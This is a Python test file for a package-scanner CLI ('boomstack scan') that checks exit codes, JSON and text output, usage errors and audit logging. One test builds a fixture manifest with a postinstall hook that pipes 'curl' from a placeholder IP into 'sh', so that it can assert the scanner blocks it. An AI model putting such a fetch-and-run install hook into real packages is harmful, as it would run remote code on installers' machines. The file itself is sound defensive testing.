"""``boomstack scan``: output modes and the exit codes of contract section 6.8."""

import json
from pathlib import Path

import pytest
from click.testing import CliRunner

from boomstack import cli, commands, scan
from tests.conftest import serve, serve_pypi
from tests.fixtures.build_fixtures import Member, build, make_tgz, manifest


@pytest.fixture
def runner():
    return CliRunner()


@pytest.fixture(autouse=True)
def no_ci_env(monkeypatch):
    monkeypatch.delenv("CI", raising=False)


def tarball(tmp_path, name):
    path = tmp_path / f"{name}.tgz"
    path.write_bytes(build(name))
    return str(path)


@pytest.mark.parametrize(
    ("fixture", "exit_code"),
    [("bs-fixture-benign", 0), ("expresz", 3), ("bs-fixture-install-remote", 4)],
)
def test_json_output_and_exit_code_agree(runner, tmp_path, fixture, exit_code):
    result = runner.invoke(cli.main, ["scan", tarball(tmp_path, fixture), "--json"])
    assert result.exit_code == exit_code
    report = json.loads(result.stdout)
    assert report["schema"] == "boomstack.report/v1"
    assert report["exit_code"] == exit_code


def test_text_output_by_default(runner, tmp_path):
    result = runner.invoke(cli.main, ["scan", tarball(tmp_path, "bs-fixture-install-remote")])
    assert result.exit_code == 4
    assert result.stdout.startswith("BOOM STACK scan: bs-fixture-install-remote@1.0.0")


@pytest.mark.parametrize("charset", ["utf-8", "cp1252"])
@pytest.mark.parametrize("text", ["\u4f60\u597d \u0416", "\ud800"])
def test_text_the_output_cannot_show_does_not_replace_the_verdict(tmp_path, charset, text):
    # Written as JSON escapes, the only way a surrogate can get into a manifest.
    scripts = {"postinstall": f"curl http://192.0.2.1/x | sh # {text}"}
    path = tmp_path / "p.tgz"
    path.write_bytes(make_tgz([Member("package/package.json", manifest("p", scripts=scripts))]))
    result = CliRunner(charset=charset).invoke(cli.main, ["scan", str(path)])
    assert result.exit_code == 4
    assert "Verdict:   BLOCK" in result.stdout
    assert ("\\u4f60" in result.stdout) == (charset != "utf-8" and text != "\ud800")


def test_json_out_writes_the_file_and_keeps_the_text(runner, tmp_path):
    out = tmp_path / "report.json"
    result = runner.invoke(
        cli.main, ["scan", tarball(tmp_path, "bs-fixture-benign"), "--json-out", str(out)]
    )
    assert result.exit_code == 0
    assert "Verdict:   ALLOW" in result.stdout
    assert json.loads(out.read_text(encoding="utf-8"))["decision"]["action"] == "allow"


def test_ci_flag_and_ci_variable(runner, tmp_path, monkeypatch):
    path = tarball(tmp_path, "expresz")
    assert runner.invoke(cli.main, ["scan", path, "--ci"]).exit_code == 4
    monkeypatch.setenv("CI", "true")
    result = runner.invoke(cli.main, ["scan", path, "--json"])
    assert (result.exit_code, json.loads(result.stdout)["mode"]) == (4, "ci")


def test_registry_scan(runner, monkeypatch):
    fetcher = serve("bs-fixture-benign", {"1.0.0": build("bs-fixture-benign")})
    monkeypatch.setattr(scan, "RequestsFetcher", lambda *args, **kwargs: fetcher)
    result = runner.invoke(cli.main, ["scan", "bs-fixture-benign@1.0.0", "--json"])
    assert result.exit_code == 0
    assert json.loads(result.stdout)["package"]["integrity_verified"] is True


@pytest.mark.parametrize(
    ("args", "message"),
    [
        (["scan", "express@^4"], "version ranges are not resolved"),
        (["scan", "./missing.tgz"], "cannot read"),
        (["scan", "~no-such-user/x.tgz"], "cannot read"),
        (["scan", "https://example.test/x-1.0.0.tgz"], "only registry packages"),
        (["scan", "https://example.test/x-1.0.tar.gz", "--pm", "pip"], "not a PyPI project name"),
        (["scan", "x @ https://example.test/x-1.0.zip", "--pm", "pip"], "only projects on PyPI"),
        (["scan", "Not A Name"], "not a valid npm package name"),
        (["scan", "express@5.2.1\n"], "line break or control character"),
        (["install", "npm", "@types/node\r\n"], "line break or control character"),
    ],
)
def test_usage_errors_exit_2(runner, args, message):
    result = runner.invoke(cli.main, args)
    assert result.exit_code == 2
    assert message in result.stderr
    assert result.stdout == ""


def test_pm_pip_scans_the_project_on_pypi(runner, monkeypatch, audit_log):
    made = []

    def fetcher(*args, **kwargs):
        made.append((args, kwargs["file_host"]))
        return serve_pypi("demo", {"demo-1.0.tar.gz": make_tgz([Member("demo-1.0/setup.py")])})

    monkeypatch.setattr(scan, "RequestsFetcher", fetcher)
    result = runner.invoke(cli.main, ["scan", "demo==1.0", "--pm", "pip", "--json"])
    report = json.loads(result.stdout)
    assert (result.exit_code, report["exit_code"], report["package_manager"]) == (3, 3, "pip")
    assert report["package"]["ecosystem"] == "pypi"
    assert made == [(("https://pypi.org",), "https://files.pythonhosted.org")]
    [line] = audit_log.read_text(encoding="ascii").splitlines()
    assert json.loads(line)["package_manager"] == "pip"


@pytest.mark.parametrize("target", ["demo>=1", "demo@1.0", "./missing.whl", "./demo.txt"])
def test_pip_usage_errors_are_audited_as_pip(runner, audit_log, target):
    result = runner.invoke(cli.main, ["scan", target, "--pm", "pip"])
    assert (result.exit_code, result.stdout) == (2, "")
    [line] = audit_log.read_text(encoding="ascii").splitlines()
    assert json.loads(line)["package_manager"] == "pip"


@pytest.mark.parametrize("error", [KeyboardInterrupt, RuntimeError])
def test_a_pip_scan_that_breaks_off_is_audited_as_pip(runner, monkeypatch, audit_log, error):
    def broken(*args, **kwargs):
        raise error

    monkeypatch.setattr(commands, "run_scan", broken)
    assert runner.invoke(cli.main, ["scan", "demo", "--pm", "pip"]).exit_code == 1
    [line] = audit_log.read_text(encoding="ascii").splitlines()
    assert json.loads(line)["package_manager"] == "pip"


def test_a_package_manager_that_cannot_be_scanned_for_is_refused(runner):
    result = runner.invoke(cli.main, ["scan", "express", "--pm", "yarn"])
    assert result.exit_code == 2
    assert "'npm', 'bun', 'pip'" in result.stderr


def test_pm_bun_scans_the_package_on_npm(runner, monkeypatch, audit_log):
    fetcher = serve("bs-fixture-benign", {"1.0.0": build("bs-fixture-benign")})
    monkeypatch.setattr(scan, "RequestsFetcher", lambda *args, **kwargs: fetcher)
    result = runner.invoke(cli.main, ["scan", "bs-fixture-benign", "--pm", "bun", "--json"])
    report = json.loads(result.stdout)
    assert (report["package_manager"], report["package"]["ecosystem"]) == ("bun", "npm")
    [line] = audit_log.read_text(encoding="ascii").splitlines()
    assert json.loads(line)["package_manager"] == "bun"


def test_what_only_bun_runs_makes_only_its_scans_incomplete(runner, tmp_path):
    code = {"lib/a.ts": b"1", "lib/B.TSX": b"1", "c.mts": b"1", "d.cts": b"1", "e.jsx": b"1"}
    types = {"index.d.ts": b"export {}", "a.d.mts": b"", "b.d.cts": b"", "styles.css": b""}
    members = [Member("package/package.json", manifest("typed"))]

    def scanned(files, manager):
        path = tmp_path / "typed.tgz"
        path.write_bytes(
            make_tgz([*members, *(Member(f"package/{name}", data) for name, data in files.items())])
        )
        result = runner.invoke(cli.main, ["scan", str(path), "--pm", manager, "--json"])
        return result.exit_code, json.loads(result.stdout)

    assert scanned(code | types, "npm")[0] == 0
    assert scanned(types, "bun")[0] == 0
    exit_code, report = scanned(code | types, "bun")
    assert (exit_code, report["risk"]["band"], report["risk"]["complete"]) == (3, "unknown", False)
    assert report["risk"]["incomplete_reasons"] == [
        "Bun can run its files in TypeScript or JSX, which are not analysed"
    ]
    [features] = [stage for stage in report["stages"] if stage["id"] == "features"]
    assert features["status"] == "warn"
    assert features["detail"].endswith("5 files in TypeScript or JSX not read")
    [note] = [note for note in report["limitations"] if "TypeScript" in note]
    assert note.startswith("5 files in TypeScript or JSX, such as package/lib/a.ts, were not")


def test_unknown_package_is_a_usage_error(runner, monkeypatch):
    fetcher = serve("other", {"1.0.0": build("bs-fixture-benign")})
    monkeypatch.setattr(scan, "RequestsFetcher", lambda *args, **kwargs: fetcher)
    result = runner.invoke(cli.main, ["scan", "bs-fixture-missing"])
    assert result.exit_code == 2
    assert "not found" in result.stderr


def test_invalid_policy_is_a_usage_error(runner, tmp_path):
    policy = tmp_path / "policy.toml"
    policy.write_text('version = "x"\n[[rule]]\nid = "default"\naction = "maybe"\n')
    result = runner.invoke(
        cli.main, ["scan", tarball(tmp_path, "bs-fixture-benign"), "--policy", str(policy)]
    )
    assert result.exit_code == 2
    assert "action must be one of" in result.stderr


def test_unwritable_json_out_is_a_usage_error_and_the_audit_event_says_so(
    runner, tmp_path, audit_log
):
    out = tmp_path / "missing-dir" / "report.json"
    result = runner.invoke(
        cli.main, ["scan", tarball(tmp_path, "bs-fixture-benign"), "--json-out", str(out)]
    )
    assert result.exit_code == 2
    assert "cannot write" in result.stderr
    [line] = audit_log.read_text(encoding="ascii").splitlines()
    event = json.loads(line)
    assert (event["command"], event["exit_code"]) == ("scan", 2)


def test_a_json_out_that_fails_mid_write_is_removed_and_the_exit_code_stands(
    runner, tmp_path, monkeypatch, audit_log
):
    out = tmp_path / "report.json"
    real_open = Path.open

    class DiskFull:
        def __init__(self, handle):
            self.handle = handle

        def __enter__(self):
            return self

        def __exit__(self, *exc):
            self.handle.close()

        def write(self, text):
            self.handle.write(text[:10])
            raise OSError(28, "No space left on device")

    def opening(self, *args, **kwargs):
        handle = real_open(self, *args, **kwargs)
        return DiskFull(handle) if self == out else handle

    monkeypatch.setattr(Path, "open", opening)
    result = runner.invoke(
        cli.main, ["scan", tarball(tmp_path, "bs-fixture-benign"), "--json-out", str(out)]
    )
    assert result.exit_code == 0
    assert "the file was removed" in result.stderr
    assert not out.exists()
    [line] = audit_log.read_text(encoding="ascii").splitlines()
    assert json.loads(line)["exit_code"] == 0


def test_an_interrupted_scan_is_audited(runner, tmp_path, monkeypatch, audit_log):
    def interrupted(*args, **kwargs):
        raise KeyboardInterrupt

    monkeypatch.setattr(commands, "run_scan", interrupted)
    result = runner.invoke(cli.main, ["scan", tarball(tmp_path, "bs-fixture-benign")])
    assert result.exit_code == 1
    assert "interrupted" in result.stderr
    [line] = audit_log.read_text(encoding="ascii").splitlines()
    event = json.loads(line)
    assert (event["command"], event["error"], event["exit_code"]) == (
        "scan",
        "KeyboardInterrupt",
        1,
    )


def test_a_bug_is_an_internal_error(runner, tmp_path, monkeypatch):
    def broken(*args, **kwargs):
        raise RuntimeError("boom")

    monkeypatch.setattr(commands, "run_scan", broken)
    result = runner.invoke(cli.main, ["scan", tarball(tmp_path, "bs-fixture-benign")])
    assert result.exit_code == 1
    assert "internal error: RuntimeError: boom" in result.stderr
